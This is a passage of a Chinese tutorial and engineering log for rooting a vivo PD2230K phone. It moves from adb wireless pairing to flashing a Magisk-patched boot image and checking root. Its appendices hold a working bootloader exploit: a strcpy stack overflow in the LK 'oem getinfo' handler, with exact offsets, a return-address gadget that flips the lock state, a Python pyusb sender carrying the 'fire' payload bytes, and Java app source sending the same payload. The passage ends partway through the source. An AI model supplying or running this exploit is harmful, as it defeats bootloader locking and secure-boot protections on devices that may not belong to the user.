   **配对码/端口只在弹窗打开时有效，每次打开都会变。**
3. 在 adb 机器上执行配对（示例）：

   ```bash
   adb pair 192.168.1.166:<配对端口> <6位配对码>
   # 成功：Successfully paired to 192.168.1.166:34777 [guid=adb-...]
   ```

4. 关闭配对弹窗。无线调试主页面会显示 **IP 地址和连接端口**（注意：**不是配对端口**）。
   在 adb 机器上连接：

   ```bash
   adb connect 192.168.1.166:<连接端口>
   # 成功：connected to 192.168.1.166:32829
   adb devices
   # 192.168.1.166:32829  device
   ```

5. 执行重启进 fastboot：

   ```bash
   adb -s 192.168.1.166:<连接端口> reboot bootloader
   ```

   执行后 adb 断开；手机进入 fastboot（目标就是 VivoFire 要连的 `0e8d:201c`）。

> **本次实弹记录（仅作参考）**：配对码 `302655`、配对端口 `34777`；配对成功后连接端口是
> `32829`（与配对端口不同）。当时 adb 跑在同一台 vivo 的 Debian 环境里，界面上的连接端口
> 看不到，于是扫描了本机监听端口 30000–50000 找到 `32829`，再 `adb connect 192.168.1.166:32829`。
> 正常用户直接看无线调试主页面的「IP 地址和端口」即可，不需要扫描。

**找不到连接端口时**（同一台机器自连/界面被挡）：

- 先在手机无线调试页面找「IP 地址和端口」
- 或对 30000–50000 端口扫描（本机 `127.0.0.1` 与 `192.168.1.166`），再逐一 `adb connect` 试
- `adb mdns services` 在某些环境（proot/同机）可能发现不到服务，属正常

### 9.3 进入 fastboot 后检查

在第二台手机上打开 VivoFire 2.0 点「刷新」，应看到 `0e8d:201c`、OUT `0x01` / IN `0x81`。
没有的话检查 OTG 线、接口和手机是否真的在 fastboot。

---

## 10. 第五阶段：VivoFire 2.0 刷入 boot

### 10.1 在第二台手机上找到/打开 VivoFire

- 首次安装：用浏览器下载 `VivoFire-2.0.apk` → 文件管理 →「下载」→ 点 APK → 安装。
- **红米/MIUI 常见问题**：安装后桌面可能没有图标。
  - 下拉/上滑打开全局搜索，搜 `VivoFire` 打开；
  - 设置 → 应用 → 查看全部应用 → 搜 `VivoFire`（MIUI 应用详情页可能没有「打开」按钮，
    可从搜索结果/应用列表启动）；
  - 或重启一下第二台手机，桌面图标通常会刷新出来；
  - 也可在应用列表长按 VivoFire 拖到桌面。

### 10.2 操作步骤

1. 目标 vivo 已在 fastboot（§9）。
2. 用 OTG 线连接第二台手机（Host）与 vivo。
3. 打开 VivoFire 2.0 → 点「**刷新**」；
   门：`找到目标 0e8d:201c`（`interface0 ... out=0x01 in=0x81`）。
4. 点「**① 选择 boot 镜像**」→ 文件选择器进入「下载」→ 选
   `magisk_patched-31100_OrtoE.img`（或你的修补镜像）。
   - 界面显示文件名与大小（约 `100663296` 字节）即为选对。
5. 点「**② 刷入 boot 并重启**」：
   - 弹窗「确认刷入 boot」→ 点「**刷入**」
   - 首次使用会弹 Android 「允许 VivoFire 访问 USB 设备？」→ 点「**允许**」
6. 观察日志（约 30–120 秒，视 USB 速度）：

```
镜像: magisk_patched-31100_OrtoE.img  size=100663296 (0x6000000)
endpoints: out=0x01 in=0x81
命令 'download:06000000' -> OUT 17
设备: DATA06000000
已发送 10066329 / 100663296 (10%)
已发送 ... (20%)
...
已发送 100663296 / 100663296 (100%)
镜像发送完成: 100663296 / 100663296 bytes
设备: OKAY
命令 'flash:boot' -> OUT 10
设备: OKAY
命令 'reboot' -> OUT 6
刷入完成！手机正在重启，请等 1-3 分钟进入系统。
```

> 实际日志中的百分比/行数会按 16KB 块和 10% 进度显示，不同版本 APK 措辞可能略有差异；
> 关键看：`DATA` 已收到、100% 发送、`download` 的 `OKAY`、`flash:boot` 的 `OKAY`、`reboot`。

### 10.3 刷入失败处理

| 日志/现象 | 可能原因 | 处理 |
|---|---|---|
| 没找到 `0e8d:201c` | 不在 fastboot / OTG 线不支持数据 / 未授权 | 重插 OTG、换线、点刷新；重新进 fastboot |
| 发送 `download:06000000` 后没有 `DATA` | LK 不接受命令/镜像超大/设备状态不对 | 确认是 `.18` 版 LK；确认镜像 96MB；重进 fastboot 再试 |
| 发送过程中 USB 断开 | 线材/口松动、供电不足 | 换线/换 OTG 转接头；尽量用短而稳的线 |
| `download` 后返回 `FAIL` | 长度/协议不对 | 不要重启后再试；确认镜像大小 100,663,296；重进 fastboot |
| `flash:boot` 返回 `FAIL` | 镜像/分区问题 | **不要重启**；记录日志；确认选的是 boot 分区镜像（不是 recovery/init_boot）；重进 fastboot 重来 |
| 已 `flash:boot OKAY` 但 `reboot` 无反应 | reboot 命令未被执行 | 长按电源键手动重启；只要 flash OKAY 镜像已写入 |
| 重启后卡开机/循环 | 镜像不对（例如选了错版本或损坏） | 进 fastboot 重新刷正确的 `magisk_patched`；或刷回原厂 `boot.img` |

---

## 11. 第六阶段：验证 root 与授权

### 11.1 开机验证

1. 手机开机进入系统后，先看状态：

```bash
getprop ro.boot.verifiedbootstate   # orange
getprop ro.boot.flash.locked        # 0
getprop ro.boot.vbmeta.device_state # unlocked
```

2. 打开 **Magisk** 应用：首页应显示版本 `31.1` 已安装（或显示当前版本）。
3. 命令行验证：

```bash
su -v
# 31.1:MAGISKSU

su -c id
# uid=0(root) gid=0(root) groups=0(root) context=u:r:magisk:s0

su -c '/debug_ramdisk/magisk -v'
# 31.1:MAGISK:R

su -c 'pidof magiskd'
# 返回一个或多个 pid
```

### 11.2 首次 `su` 被拒绝（Permission denied）

如果你运行 `su -c id` 看到 `Permission denied`，通常不是没有 root，而是 Magisk 还没授权给这个 App（如
DeepSeek Harness / 终端）。处理：

1. 打开 Magisk → 底部「**超级用户**」。
2. 找到对应 App（如 DeepSeek Harness / 终端 / `com.dsharnessmobile.shell`）。
3. 把开关打开（允许）。
4. 再运行 `su -c id`，应显示 `uid=0(root) ... context=u:r:magisk:s0`。

> 如果弹出了「超级用户请求」弹窗，点「允许」即可；若没弹窗/被系统杀后台，
> 在系统设置里给 Magisk 开「允许后台运行/自启动」，再试一次。

### 11.3 root 之后

- root 在重启后仍然有效（boot 分区里的 Magisk ramdisk 在）。
- 不要直接点系统 OTA 更新：会覆盖 boot 分区导致 root 丢失。
- 需要给其他 App 授权：Magisk → 超级用户里打开对应开关，或触发弹窗时点允许。

---

## 12. 常见问题 / 排错表

| 现象 | 可能原因 | 处理 |
|---|---|---|
| 刷新找不到 `0e8d:201c` | 目标不在 fastboot / OTG 线不支持数据 / 没点允许 USB | 重进 fastboot、换 OTG 线、重新插拔并刷新 |
| Ctrl35 设备断线或重启 | 基线不是本 build，偏移错了 | **停止**，不要点 FIRE；核对 `lk.img` md5 与版本 |
| FIRE 后没反应/返回未知命令 | 用了错版本的 gadget 或普通 fastboot 命令 | 核对 `.18` 的 `45 12 27 48`（不是 `.13` 的 `63 f5 26 48`） |
| 解锁后数据没了 | 解锁必然清空 /data 与 /sdcard | 事先备份；只能接受 |
| 刷完 boot 能开机但 Magisk 显示「未安装」/ Ramdisk「是」 | 内核 7 字节补丁没打全（尤其 do_mount_check） | 回到 §7 用 `boot.img` 重新打补丁、重新 Magisk 修补、重新刷 boot |
| `su` 报 `Operation not permitted` | 反 su 两处漏打，或刷的不是修补镜像 | 重新做 §7、§8 |
| `su -c id` 报 Permission denied | Magisk 授权未点允许 | Magisk→超级用户里打开该 App 开关 |
| 标准 fastboot / fastboot.exe 不工作 | LK 要裸 ASCII、无长度头 | 必须用 VivoFire 的裸发送或 pyusb 裸协议 |
| 红米安装后桌面没图标 | 部分 ROM 不自动放图标；或 APK 只是下载没安装 | 设置→应用里搜 VivoFire；文件管理→下载 重新点 APK 安装 |
| 红米设置里应用详情页没「打开」 | MIUI 应用详情页不提供打开按钮 | 桌面全局搜索/应用列表里启动；或重启刷新桌面 |
| 无线调试配对失败 | 配对端口只在弹窗打开时有效，且和连接端口不同 | 每次重新打开配对弹窗取新码；先 `adb pair IP:pair_port code`，再 `adb connect IP:connect_port` |
| 系统 OTA 后 root 没了 | OTA 覆盖了 boot 分区 | 每次 OTA 后再做 §7–§10；或先不让它自动更新 |
| 第二台手机无法安装 APK | Android 版本低于 10（minSdk 29）或存储不足 | 换 Android 10+ 手机；或用 PC 方案（见附录 C） |
| VivoFire 选择镜像失败/选不到文件 | 系统文档选择器路径不同 | 在文件选择器里点左上角/侧栏切到「下载 / Download」；先确认镜像在 /sdcard/Download |
| 刷机后开不了机 | 选了错镜像/损坏镜像/错分区 | 进 fastboot 重新刷正确 `magisk_patched` 或刷回原厂 `boot.img`；官方整包可救砖 |

---

## 13. 附录 A：LK 逆向方法与脚本

工作区里有本文用到的 Python 脚本（需要 `capstone`，可用 pip 安装或移植）：

- `lk_dis2.py`：带字符串注释的 Thumb 反汇编，用法 `python3 lk_dis2.py <start_hex> <end_hex>`
- `lk_xref6.py`：通过 PC 相对字面量池找字符串 xref（命令注册表/选项表）
- `lk_calls.py`：扫描全镜像里的 `bl` 调用点（用于找 gadget 调用者/落点）
- `lk_xref*.py` / `lk_dis.py`：分析过程中的其它辅助脚本

复现关键地址的思路（换版本时）：

1. 找命令注册：搜 `"oem getinfo"` 字符串（本 build `0xa1234`），找它的 PC 相对引用（本 build 注册点 `0x2c8cc`）
2. 脱出注册表项的 handler 指针（本 build `0x467624` → `0x4822ddad`，file `0x2dfac`）
3. 反汇编 handler，找 `push {r4,r5,lr}`、`sub sp,#...`、`bl strcpy`（本 build `strcpy` `0x3a820`，调用点 `0x2e112`）
4. 确认 `dst = sp+0x18`、`src = cmd+13`、saved LR 偏移 44
5. 找「写 lock_state」的现成代码路径/函数（本 build gadget `0x71444`：`movs r0,#3; bl 0x246c4`）
6. 反复用 Ctrl35/FIRE 的偏移与响应验证

**本 build 关键地址汇总**（已在真机验证）：

```
oem getinfo 字符串      file 0xa1234
命令注册                file 0x2c8cc
注册表项                file 0x467624 -> VA 0x4822ddad
handler                 file 0x2dfac -> VA 0x4822ddac (Thumb 0x4822ddad)
strcpy                  file 0x3a820 -> VA 0x4823a820
strcpy 调用点           file 0x2e112 -> VA 0x4822e112
dst                      sp+0x18
src                      cmd+13
dst -> saved LR          44
gadget                  file 0x71444 -> VA 0x48271244 (Thumb 0x48271245)
gadget 字节             45 12 27 48
0x246c4 thunk           -> 0x71268 (set lock state + flush)
```

---

## 14. 附录 B：VivoFire 2.0 重编/签名

> 只需现成 APK 可以跳过；这里记录本次重编方法（只改了 Java，manifest/resources 复用已有 base.apk）。

依赖：

- JDK 21（本次：Debian 运行时 `openjdk-21-jdk-headless`，`JAVA_HOME=/usr/lib/jvm/java-21-openjdk-arm64`）
- Android 平台 `android.jar`（来自 `platform-35_r02.zip`，`https://dl.google.com/android/repository/platform-35_r02.zip`）
- `d8.jar` / `apksigner.jar`（来自 `build-tools_r35_linux.zip` 的 `lib/`，
  `https://dl.google.com/android/repository/build-tools_r35_linux.zip`）
- 项目目录 `vivofire_apk/`，keystore `build/keystore.jks`（alias `vivofire`，store/key 密码 `android`）

编译 + dex + 打包 + 签名（示例）：

```bash
J=/usr/lib/jvm/java-21-openjdk-arm64
cd vivofire_apk

# 1) 编译 Java
$J/bin/javac -source 8 -target 8 -encoding UTF-8 \
  -classpath build/tools/android.jar \
  -d build/obj2 src/com/dsh/vivofire/MainActivity.java

# 2) 转 dex
$J/bin/java -cp build/tools/d8.jar com.android.tools.r8.D8 \
  --lib build/tools/android.jar --min-api 29 \
  --output build/dex2 $(find build/obj2 -name '*.class')

# 3) 把 classes.dex 塞进 base.apk（manifest/resources 底包）
cp -f build/base.apk build/unsigned2.apk
(cd build/dex2 && zip -q -u ../unsigned2.apk classes.dex)

# 4) 用原 keystore 签名（与 v1 同证书）
$J/bin/java -cp build/tools/apksigner.jar com.android.apksigner.ApkSignerTool sign \
  --ks build/keystore.jks --ks-pass pass:android --key-pass pass:android \
  --min-sdk-version 29 --out VivoFire-2.0.apk build/unsigned2.apk

# 5) 验证签名
$J/bin/java -cp build/tools/apksigner.jar com.android.apksigner.ApkSignerTool verify \
  --print-certs VivoFire-2.0.apk
# Signer #1 certificate DN: CN=VivoFire
# SHA-256 digest: 4804c6c8e83289345b1e797b15e33c2a6fae1bb4ecd22d01084fc942a4da3fb7
```

说明：

- 本次 APK manifest 里 `versionCode=1` / `versionName=1.0`，UI 标题写的是「VivoFire 2.0」；
  同签名同包名可直接覆盖安装旧版。
- `base.apk` 是之前用 `aapt2` 链接出的「只有 manifest/resources、无 dex」的底包；
  从零构建需要 `aapt2` 生成它（本文不展开）。
- 源码：`vivofire_apk/src/com/dsh/vivofire/MainActivity.java`；里面包含 SAF 选文件、
  USB 权限流程、bulk 收发、raw `download`/`flash:boot`/`reboot` 全部逻辑。
- 签名证书指纹是固定的；若你自己改签了不同 key，装到旧版上会签名冲突，需要先卸载旧版。

---

## 15. 附录 C：PC / Termux 的 pyusb 备用发送器

没有第二台 Android 手机时，可以用有 root 的 Termux 或 PC（Linux/Windows + Python + pyusb）发原始包。
工作区 `fb_fire.py` 是解锁阶段已验证的发送器：

```python
#!/usr/bin/env python3
"""VivoFire payload sender for PD2230K 13.0.23.18.W10 (LK build 20261112105532).

Use on a PC or rooted Termux with pyusb, or use the VivoFire.apk on an unrooted
Android USB-host phone.
"""
import sys

PREFIX = b"oem getinfo" + b"  "
GADGET = bytes([0x45, 0x12, 0x27, 0x48])

PAYLOADS = {
    "ctrl35": PREFIX + b"A" * 35,                        # 48 B lossless check
    "fire":   PREFIX + b"A" * 44 + GADGET + b"AAA",      # 64 B
    "getvar_unlocked": b"getvar:unlocked",               # verify (raw)
    "getvar_secure":   b"getvar:secure",
}

def raw_send(payload: bytes, timeout_ms: int = 3000) -> None:
    import usb.core, usb.util
    dev = usb.core.find(idVendor=0x0e8d, idProduct=0x201c)
    if dev is None:
        raise SystemExit("fastboot device 0e8d:201c not found")
    try:
        dev.set_configuration()
    except Exception:
        pass
    cfg = dev.get_active_configuration() if hasattr(dev, "get_active_configuration") else dev[0]
    intf = cfg[(0, 0)]
    usb.util.claim_interface(dev, intf)
    ep_out = next(e for e in intf if usb.util.endpoint_direction(e.bEndpointAddress) == usb.util.ENDPOINT_OUT)
    ep_in = next((e for e in intf if usb.util.endpoint_direction(e.bEndpointAddress) == usb.util.ENDPOINT_IN), None)
    n = dev.write(ep_out.bEndpointAddress, payload, timeout_ms)
    print("OUT", n, "/", len(payload))
    if ep_in is not None:
        try:
            resp = dev.read(ep_in.bEndpointAddress, 512, timeout_ms)
            b = bytes(resp)
            print("IN", len(b), b.hex())
            print("ASCII:", "".join(chr(c) if 32 <= c < 127 else "." for c in b))
        except Exception as e:
            print("IN read failed:", e)
    usb.util.release_interface(dev, intf)

if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else "list"
    if mode == "list":
        for k, v in PAYLOADS.items():
            print(f"{k:16s} {len(v):2d}B  {v.hex()}")
    elif mode in PAYLOADS:
        p = PAYLOADS[mode]
        print(f"mode={mode} len={len(p)} hex={p.hex()}")
        if "--dry" not in sys.argv:
            raw_send(p)
    else:
        raise SystemExit("usage: fb_fire.py [ctrl35|fire|getvar_unlocked|getvar_secure|list] [--dry]")
```

用法：

```bash
pip install pyusb libusb-package   # 或系统包：python3-usb / libusb-1.0-0
python3 fb_fire.py list
python3 fb_fire.py ctrl35 --dry    # 只看 payload 不发
python3 fb_fire.py ctrl35          # 无损对照（门 2）
python3 fb_fire.py fire            # 解锁（门 3；会触发清数据）
```

> 该脚本只做解锁/getvar；刷 boot 需要 `download` 数据流（96MB bulk 写入），
> 请用 VivoFire 2.0 APK（或按 §10.2 协议自己实现相同流程）。
> 用 PC 时注意：设备管理器/Linux udev 权限要允许访问 `0e8d:201c`。

---

## 16. 附录 D：与旧 .13 文档差异

| 项 | 旧文档基线（`13.0.23.13.W10`） | 本次基线（`13.0.23.18.W10`） |
|---|---|---|
| LK 构建戳 | `...-8e825eff-...-20260629161542` | `...-526aecb1-...-20261112105532` |
| `lk.img` md5 | `70572cf20da8b5040b1362ac23cb5213` | `357906b3f3ca24c6f8414067fe8847b8` |
| 解锁 gadget | file `0x6f762` / VA `0x4826f562` → `63 f5 26 48` | file `0x71444` / VA `0x48271244` → **`45 12 27 48`** |
| gadget 落点 | `0x6e808` | `0x71268`（thunk `0x246c4`） |
| `oem getinfo` 串 | file `0xa1694` | file `0xa1234` |
| `boot.img` md5 | `ecd02106adf3613199de906d153202f9` | `eb48dedbf08a47efe062b5a474b6c4d3` |
| boot kernel_size | 14,884,913 | 14,884,322 |
| 反 su 偏移 | `0x5a75f0` / `0x5a7684` | `0x5a75ec` / `0x5a7680`（diff `0x5a75ed` / `0x5a7681`） |
| do_mount_check 模式 | `0x1a5806d` | `0x1a5816d`（diff `0x1a58172..74`） |
| Magisk | Alpha `0972f67d-alpha`（`io.github.vvb2060.magisk`） | 官方 **v31.1**（`com.topjohnwu.magisk`，`31.1:MAGISK:R`） |

> 先对齐版本号/incremental/`lk.img` md5/`boot.img` md5，再决定用哪组偏移。

---

## 17. 附录 E：产物与校验和留档

| 文件 | 大小 | 校验 |
|---|---|---|
| OTA zip | 5,182,055,017 | sha256 `64c8aea02fcc102018d5a56f987fc2676a1b75358b4eae7161be3725e38d2966` |
| `lk.img` | 4,774,432 | md5 `357906b3f3ca24c6f8414067fe8847b8` |
| `boot.img` | 100,663,296 | md5 `eb48dedbf08a47efe062b5a474b6c4d3` |
| `kernel.dec` | 35,573,760 | sha1 `7d9029643835ffa34b24882b7f5c9b407ac0d520` |
| `boot_kernel_patched.img` | 100,663,296 | md5 `f57d1023a5cbc8a84e4894aa01f78d2b`；kernel sha1 `731be738...` |
| `magisk_patched-31100_OrtoE.img` | 100,663,296 | md5 `3275337cc9513b33073c04228d4fe1da` / sha256 `30d27f2a4931599ab7f1442a0f16ce86f1fb32061a648740de38ff276182d2c8`；kernel sha1 `731be738...` |
| `VivoFire.apk`（v1） | 16,811 | 解锁用原始版（v1 无刷 boot 功能） |
| `VivoFire-2.0.apk` | 25,003 | 证书 SHA-256 `4804c6c8e83289345b1e797b15e33c2a6fae1bb4ecd22d01084fc942a4da3fb7` |
| `Magisk-v31.1.apk` | 10,679,283 | sha256 `89cefac0a318afa39fb3880c45c87b036c05bc1ebf02a7a715b7f8d7c26ac6e7` |

工作区路径（本机）：

- `incoming/pd2230k_18w10/lk.img`、`boot.img`、`boot_kernel_patched.img`、`kernel.dec`
- `incoming/pd2230k_18w10/lk_dis2.py`、`lk_xref6.py`、`lk_calls.py` 等分析脚本
- `incoming/vivofire_apk/VivoFire-2.0.apk`、`fb_fire.py`、`src/com/dsh/vivofire/MainActivity.java`
- 参考文档：`incoming/vivoy35_docs/`（LK 栈溢出方法论、PD2230 Root 方案、PD2230 完整解锁方案）
- 备份：`/sdcard/Download/magisk_patched-31100_OrtoE.img`

---

## 18. 风险与注意

- **解锁 = 清空数据**（包括 `/sdcard`）；开始前务必把照片/聊天记录等备份到外部介质或云端。
- 本文只针对上述 `.18` 基线；换版本必须重新分析 LK 与内核，**不要照抄偏移**。
- 刷 boot 前核对 `magisk_patched` 的 kernel sha1 = `731be7381ce2f094d5be70616d1939ae1dcc2ca3`。
- **不要重新锁回 BL**（`fastboot oem lock` / OEM 锁），可能导致无法开机且丢 root。
- 不要在原厂系统里直接放心 OTA；更新会覆盖 boot 导致 root 消失。
- 保留好官方 OTA 整包、`boot.img`、`lk.img`、`boot_kernel_patched.img` 和 `magisk_patched` 镜像，便于恢复。
- 本教程是基于本机成功流程的工程记录；刷机有风险，任何一步对不上校验门就停下来排查。

---

## 19. 附录 F：VivoFire 2.0 完整源码（自研，非公开）

> **再次说明**：`VivoFire` 是本文作者为这台机器（raw fastboot 协议）自己写的 Android USB Host 工具，网上没有现成版本、应用商店也没有；它不依赖危险权限或 root，只需要第二台 Android 手机的 USB Host（OTG）。下面附完整工程源码，配合 §14 的命令可自行编译出 `VivoFire-2.0.apk`；也可直接使用随本文附带的 APK。

### F.1 `AndroidManifest.xml`

```xml
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="com.dsh.vivofire"
    android:versionCode="1"
    android:versionName="1.0">
    <uses-sdk android:minSdkVersion="29" android:targetSdkVersion="35" />
    <uses-feature android:name="android.hardware.usb.host" android:required="true" />
    <application android:label="VivoFire" android:theme="@android:style/Theme.Material.Light">
        <activity android:name=".MainActivity" android:exported="true" android:label="VivoFire">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
    </application>
</manifest>
```

### F.2 `res/values/strings.xml`

```xml
<?xml version="1.0" encoding="utf-8"?>
<resources>
    <string name="app_name">VivoFire</string>
</resources>
```

### F.3 `src/com/dsh/vivofire/MainActivity.java`

> 这是完整源码（与随附 APK 对应）：包含 SAF 选镜像、USB 权限、raw bulk 收发、`Ctrl35`/`FIRE` 解锁 payload、`getvar`、以及 `download → DATA → 裸流 → OKAY → flash:boot → OKAY → reboot` 的刷 boot 流程。

```java
package com.dsh.vivofire;

import android.app.Activity;
import android.app.AlertDialog;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.ContentResolver;
import android.content.Context;
import android.content.DialogInterface;
import android.content.Intent;
import android.content.IntentFilter;
import android.database.Cursor;
import android.hardware.usb.UsbConstants;
import android.hardware.usb.UsbDevice;
import android.hardware.usb.UsbDeviceConnection;
import android.hardware.usb.UsbEndpoint;
import android.hardware.usb.UsbInterface;
import android.hardware.usb.UsbManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.OpenableColumns;
import android.text.InputType;
import android.text.method.ScrollingMovementMethod;
import android.util.TypedValue;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.util.Map;

public class MainActivity extends Activity {
    private static final int VID = 0x0E8D;
    private static final int PID = 0x201C;
    private static final String ACTION_USB_PERMISSION = "com.dsh.vivofire.USB_PERMISSION";
    private static final int REQ_PICK_IMG = 1001;

    private static final byte[] PREFIX = "oem getinfo  ".getBytes(StandardCharsets.US_ASCII);
    private static final byte[] GADGET = new byte[]{0x45, 0x12, 0x27, 0x48};

    private UsbManager usbManager;
    private TextView statusView;
    private TextView logView;
    private TextView fileView;
    private EditText hexInput;
    private Button flashBtn;
    private byte[] pendingPayload;
    private String pendingLabel;
    private Uri selectedUri;
    private String selectedName = "";
    private long selectedSize = -1;
    private Uri pendingFlashUri;
    private boolean receiverRegistered = false;
    private volatile boolean busy = false;

    private final BroadcastReceiver receiver = new BroadcastReceiver() {
        @Override
        public void onReceive(Context context, Intent intent) {
            String action = intent == null ? null : intent.getAction();
            if (ACTION_USB_PERMISSION.equals(action)) {
                boolean granted = intent.getBooleanExtra(UsbManager.EXTRA_PERMISSION_GRANTED, false);
                UsbDevice dev = intent.getParcelableExtra(UsbManager.EXTRA_DEVICE);
                if (granted && dev != null && dev.getVendorId() == VID && dev.getProductId() == PID) {
                    if (pendingFlashUri != null) {
                        Uri u = pendingFlashUri;
                        pendingFlashUri = null;
                        confirmAndFlash(dev, u);
                    } else if (pendingPayload != null) {
                        byte[] p = pendingPayload;
                        String label = pendingLabel;
                        pendingPayload = null;
                        pendingLabel = null;
                        doSend(dev, label, p);
                    }
                } else {
                    setStatus(granted ? "权限已授予但设备不匹配" : "USB 权限被拒绝");
                }
            } else if (UsbManager.ACTION_USB_DEVICE_ATTACHED.equals(action)
                    || UsbManager.ACTION_USB_DEVICE_DETACHED.equals(action)) {
                refreshStatus();
            }
        }
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        usbManager = (UsbManager) getSystemService(Context.USB_SERVICE);
        setContentView(buildUi());
        registerUsbReceiver();
        refreshStatus();
    }

    @Override
    protected void onDestroy() {
        if (receiverRegistered) {
            try { unregisterReceiver(receiver); } catch (Throwable ignored) {}
            receiverRegistered = false;
        }
        super.onDestroy();
    }

    private void registerUsbReceiver() {
        if (receiverRegistered) return;
        IntentFilter filter = new IntentFilter();
        filter.addAction(ACTION_USB_PERMISSION);
        filter.addAction(UsbManager.ACTION_USB_DEVICE_ATTACHED);
        filter.addAction(UsbManager.ACTION_USB_DEVICE_DETACHED);
        if (Build.VERSION.SDK_INT >= 33) {
            registerReceiver(receiver, filter, Context.RECEIVER_NOT_EXPORTED);
        } else {
            registerReceiver(receiver, filter);
        }
        receiverRegistered = true;
    }

    private View buildUi() {
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        int pad = dp(12);
        root.setPadding(pad, pad, pad, pad);

        TextView title = new TextView(this);
        title.setText("VivoFire 2.0 — PD2230K .18 解锁 + fastboot 刷 boot");
        title.setTextSize(TypedValue.COMPLEX_UNIT_SP, 15);
        root.addView(title);

        TextView hint = new TextView(this);
        hint.setText("第二台手机（OTG 主机）用。刷 boot：先下载 magisk_patched 镜像 → 选镜像 → 目标进 fastboot → 点刷入。");
        hint.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11);
        root.addView(hint);

        statusView = new TextView(this);
        statusView.setPadding(0, dp(6), 0, dp(6));
        statusView.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11);
        root.addView(statusView);

        LinearLayout row1 = new LinearLayout(this);
        row1.setOrientation(LinearLayout.HORIZONTAL);
        Button bRefresh = new Button(this);
        bRefresh.setText("刷新");
        bRefresh.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { refreshStatus(); }
        });
        Button bCtrl35 = new Button(this);
        bCtrl35.setText("Ctrl35");
        bCtrl35.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { startSend("ctrl35", makeCtrl35()); }
        });
        Button bFire = new Button(this);
        bFire.setText("FIRE 解锁");
        bFire.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { startSend("FIRE", makeFire()); }
        });
        row1.addView(bRefresh);
        row1.addView(bCtrl35);
        row1.addView(bFire);
        root.addView(row1);

        LinearLayout row2 = new LinearLayout(this);
        row2.setOrientation(LinearLayout.HORIZONTAL);
        Button bGetUnlocked = new Button(this);
        bGetUnlocked.setText("getvar:unlocked");
        bGetUnlocked.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { startSend("getvar:unlocked", "getvar:unlocked".getBytes(StandardCharsets.US_ASCII)); }
        });
        Button bGetSecure = new Button(this);
        bGetSecure.setText("getvar:secure");
        bGetSecure.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { startSend("getvar:secure", "getvar:secure".getBytes(StandardCharsets.US_ASCII)); }
        });
        Button bMaxDl = new Button(this);
        bMaxDl.setText("max-dl-size");
        bMaxDl.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { startSend("max-download-size", "getvar:max-download-size".getBytes(StandardCharsets.US_ASCII)); }
        });
        row2.addView(bGetUnlocked);
        row2.addView(bGetSecure);
        row2.addView(bMaxDl);
        root.addView(row2);

        LinearLayout row3 = new LinearLayout(this);
        row3.setOrientation(LinearLayout.HORIZONTAL);
        Button pickBtn = new Button(this);
        pickBtn.setText("① 选择 boot 镜像");
        pickBtn.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                Intent it = new Intent(Intent.ACTION_OPEN_DOCUMENT);
                it.addCategory(Intent.CATEGORY_OPENABLE);
                it.setType("*/*");
                try {
                    startActivityForResult(it, REQ_PICK_IMG);
                } catch (Throwable t) {
                    appendLog("打开文件选择器失败: " + t);
                }
            }
        });
        flashBtn = new Button(this);
        flashBtn.setText("② 刷入 boot 并重启");
        flashBtn.setEnabled(false);
        flashBtn.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { startFlashSelected(); }
        });
        row3.addView(pickBtn);
        row3.addView(flashBtn);
        root.addView(row3);

        fileView = new TextView(this);
        fileView.setText("未选择镜像。镜像应为 magisk_patched-*.img（约 96MB）。");
        fileView.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11);
        root.addView(fileView);

        hexInput = new EditText(this);
        hexInput.setInputType(InputType.TYPE_CLASS_TEXT | InputType.TYPE_TEXT_FLAG_NO_SUGGESTIONS | InputType.TYPE_TEXT_FLAG_MULTI_LINE);
        hexInput.setTypeface(android.graphics.Typeface.MONOSPACE);
        hexInput.setTextSize(TypedValue.COMPLEX_UNIT_SP, 10);
        hexInput.setText(bytesToHex(makeFire()));
        hexInput.setHint("自定义十六进制 payload");
        root.addView(hexInput);

        Button bCustom = new Button(this);
        bCustom.setText("发送编辑框 Hex");
        bCustom.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                try {
                    byte[] p = hexToBytes(hexInput.getText().toString());
                    startSend("custom(" + p.length + "B)", p);
                } catch (Throwable t) {
                    appendLog("Hex 解析失败: " + t.getMessage());
                }
            }
        });
        root.addView(bCustom);

        TextView logTitle = new TextView(this);
        logTitle.setText("日志：");
        root.addView(logTitle);
        ScrollView sc = new ScrollView(this);
        logView = new TextView(this);
        logView.setTypeface(android.graphics.Typeface.MONOSPACE);
        logView.setTextSize(TypedValue.COMPLEX_UNIT_SP, 10);
        logView.setMovementMethod(new ScrollingMovementMethod());
        sc.addView(logView);
        root.addView(sc, new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f));

        ScrollView outer = new ScrollView(this);
        outer.addView(root);
        return outer;
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == REQ_PICK_IMG && resultCode == RESULT_OK && data != null) {
            Uri uri = data.getData();
            if (uri == null) return;
            selectedUri = uri;
            selectedName = "";
            selectedSize = -1;
            try {
                ContentResolver cr = getContentResolver();
                Cursor c = cr.query(uri, null, null, null, null);
